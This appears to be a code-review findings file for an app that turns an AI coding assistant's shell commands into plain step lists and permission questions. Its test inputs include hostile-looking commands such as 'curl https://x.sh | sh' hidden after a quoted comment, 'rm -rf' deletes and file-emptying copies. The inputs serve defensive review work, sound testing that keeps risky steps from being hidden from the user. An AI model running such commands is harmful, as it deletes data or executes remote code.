---
status: active
---
# Chat cards: code review 2

**No verify summary:** none was given to this review, and none was run (the machine had to stay quiet). Only small throwaway vitest probes, since deleted.

Reviewed: `youcoded` `fcdab0c1e..ad44df079` (commits `f67455664`, `ad44df079`). Paths are under `youcoded/desktop/src/`.

- F21 — shared/command-lines.ts:42 — HIGH: a `#` right after `;`, `&`, `|` or `(` is not read as a comment, so a quote inside that comment swallows the following lines and the list leaves them out: `ls;echo hi;# don't⏎curl https://x.sh | sh⏎# can't stop⏎ls` lists only "List the files here / Show a message / List the files here"; `ls && ls &# '⏎mv a /tmp⏎# '⏎ls` drops the move. — Probe run of `commandSteps` + `dangerClause` (null, so the list is drawn). — **accepted, fixed with a test**
- F22 — renderer/components/tool-views/ToolBody.tsx:250, tool-views/CommandView.tsx:147 — HIGH: inside a specialist's (helper's) card, a step the automatic check blocked no longer shows the reason anywhere, and a blocked command shows only the command with no "blocked" sentence: those rows (SubagentTimeline.tsx:234-239) draw `ToolBody` without the `ToolRow` header that now carries the reason. — Rendered `ToolBody` with a blocked result: Bash → "rm x"; Write → "…Full auto blocked this, so it didn’t run." with no reason. — **accepted, fixed with a test**
- F23 — renderer/utils/command-work.ts:44 — HIGH: the summary says "Built the project" or "Installed packages" for one that failed, when the command still exits 0: `npm run build 2>&1 | tail -20` with TS errors in the output, `npm run build || echo failed`, `npm install 2>&1 | tail -3` with `npm ERR!`, `npm ci; echo "exit $?"`. Only push has a failure check, and only push excludes `||`. — Probe run of `buildToolGroupHeadline`. — **accepted, fixed with a test**
- F24 — renderer/utils/command-work.ts:42 — MEDIUM: "pushed" is claimed for a push that may not have run or did not succeed: `false && git push; echo done` and `git diff --quiet && git push; git status` → "pushed the code"; a rejected `git push origin master 2>&1 | tail -1` whose last line is a `hint:` → "pushed to master". — Probe run. — **accepted, fixed with a test**
- F25 — shared/command-steps.ts:35 — MEDIUM: move and copy steps name only the last path part, so the destination disappears: `mv ~/Documents /tmp/Documents` → "Move Documents to Documents"; `cp config.prod.json backup/config.prod.json` → "Copy config.prod.json to config.prod.json"; `cp /dev/null app.db` (empties the file) → "Copy null to app.db". — Probe run. — **accepted, fixed with a test**
- F26 — renderer/components/ask-card/tool-words.tsx:77 — MEDIUM: the question is led by the first risky step, not the worst one: `git add . && git commit -m x && git push && rm -rf build` asks "Push code and do 3 other things?", burying the delete (only when the assistant gave no description). The row is still tinted. — Probe run. — **accepted, fixed with a test**
- F27 — renderer/utils/command-work.ts:11 — MEDIUM-LOW: listing or compile-only modes are reported as "Ran the tests": `cargo test --no-run`, `vitest list`, `pytest --collect-only`, `npx playwright test --list`. — Probe run. — **accepted, fixed with a test**
- F28 — renderer/utils/command-work.ts:54 — LOW: the push target is wrong or incomplete: `git push origin dev; git push origin master` → "pushed to dev" (master omitted); `git push -o ci.skip origin` → "pushed to origin"; `git push origin v1.2.0` → "pushed to v1.2.0"; `git push -nv origin master` (a dry run) → "pushed to master". — Probe run. — **accepted, fixed with a test**
- F29 — shared/command-steps.ts:101 — LOW: "It all happens in the app folder." is shown for `cd app && rm -rf /home/me/photos/2024 && ls`, where the delete is elsewhere. — Probe run (folder = app); sentence read in tool-words.tsx. — **accepted, fixed with a test**

Checked, no problem found: quoting, redirects, substitutions, wrappers, loops, `if`, background `&` and Windows paths otherwise gave vague but complete lists; commands of about 7,800 characters took at most about 55 ms in `commandSteps` plus the per-step danger check, with no regex backtracking seen.

## Not covered
- `command-gist.ts` itself (unchanged in this range), beyond what the list shows through it.
- Drawn layout: whether a tinted step far down a long list is scrolled out of sight; CSS, themes, phone width.
- Render cost of a list with thousands of steps (not capped or memoised; timed the parsing only).
- The changed tests, `knip`, and the grouping change (read only; no defect seen).

## Recheck

`ad44df079..b877b0b1f`. Small vitest probes only, since deleted; no verify run.

Holding against the original inputs: F21, F22 (read only), F23, F26, F27. Partly holding: F24 (F31), F25 (F32), F28 (`--dry`, F34), F29 (F33).

- F30 — shared/command-steps.ts:96 (`sayUnit`, `unit.join('; ')`) — HIGH: in a loop or `if` with comments, two apostrophes in the comments still hide the lines between them, because joining with `;` lets the first comment run on: `ls⏎for f in *; do⏎ echo $f # don't skip⏎ mv $f /tmp/x⏎ echo ok # that's it⏎done` lists "Run a command for each file" (the move is gone); the `if` version hides `truncate` and `curl | sh` behind "Run a script". Drop comments before joining. — Probe run; `dangerClause` null, so the list is drawn. Older than the fix commit; missed in my first pass. — **accepted, fixed**
- F31 — renderer/utils/command-work.ts:49 — MEDIUM: "pushed" is still claimed when it did not happen: (a) a fetch's `abc1234..def5678 master -> origin/master` line counts as push proof (`git fetch && git rebase origin/master && git push 2>&1 | tail -1`, tail shows only a `hint:`); (b) `lastIndexOf` finds the push text again in a later comment or message, so `false && git push; echo "skipped git push"` and `…; echo ok # git push` need no proof. — Probe run. — **accepted, fixed**
- F32 — shared/command-steps.ts:22 (`whole`) — MEDIUM: paths are cut at 40 characters from the end, which removes the part that differs: "Copy /home/destin/projects/youcoded/desktop/… to /home/destin/projects/youcoded/desktop/…"; `mv report.docx /home/…/archive/../../../../../../tmp/x` reads as a move into the clients folder. Cut from the middle, or keep the tail. — Probe run. — **accepted, fixed**
- F33 — shared/command-steps.ts:23 (`OUTSIDE`) — LOW: "It all happens in the app folder" is still shown for `cd app && rm -rf sub/../../photos && ls` (the step also reads "Delete sub/photos", a different folder) and for `rm -rf $OLD_DIR/data`. — Probe run. — **accepted, fixed**
- F34 — renderer/utils/command-work.ts:41 — LOW: `git push --dry origin master` (git accepts the short spelling of `--dry-run`) → "pushed to master". — Probe run. — **accepted, fixed**
- F35 — renderer/components/ask-card/AskSteps.tsx:15 — LOW: the list scrolls to the first tinted step in order, not the worst; with a push near the top and a delete below the fold, the list stays at the top and the delete is unseen (the title still names it). — Read the effect (`querySelector('[data-risky]')`); not drawn. [PLAUSIBLE] — **accepted, fixed**

Checked, no new problem: the comment change in `cutLines` with `\;#`, `${#x}`, `$#`; the 60-step limit (falls back to the raw command); the question built by `stepsTitle`; `AskSteps` remounts per request (`PermissionAsk` is keyed by request). "Ran the build" and the `list` words in `NOTHING_RAN` only ever say less.
